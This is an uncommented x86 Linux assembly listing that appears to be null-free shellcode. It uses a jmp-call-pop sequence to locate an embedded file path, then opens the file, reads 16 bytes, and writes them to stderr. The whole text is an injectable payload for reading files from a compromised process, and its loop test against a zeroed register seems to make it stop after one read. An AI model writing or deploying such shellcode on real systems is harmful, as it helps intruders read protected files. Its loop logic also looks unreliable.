_start:
        jmp _end
_open:
        pop esi
        xor eax, eax
        xor ebx, ebx
        add ebx, 5
        add ebx, 5
        mov byte [esi+ebx], al
        xor eax, eax
        mov al, 0x5
        mov ebx, esi
        xor ecx, ecx
        xor edx, edx
        int 0x80
        sub esp, 0x7f
        sub esp, 0x7f
        mov esi, eax
        nop
        jmp _readwrite
        nop

_readwrite:
        mov ebx, esi
        mov ecx, esp
        xor eax, eax
        add eax, 0x10
        mov edx, eax
        xor eax, eax
        mov al, 0x3
        int 0x80
		push eax

        mov edx, eax
        xor ebx, ebx
        inc ebx
        inc ebx
        mov ecx, esp
        xor eax, eax
        mov al, 0x4
        int 0x80

        pop edx
		xor eax, eax
		test edx, eax
        nop
        jne _readwrite
        nop
        jmp _exit
        nop
_exit:
        add esp, 0x7f
        add esp, 0x7f
        xor eax, eax
        inc eax
        xor ebx, ebx
        int 0x80


_end:
        nop
        call _open
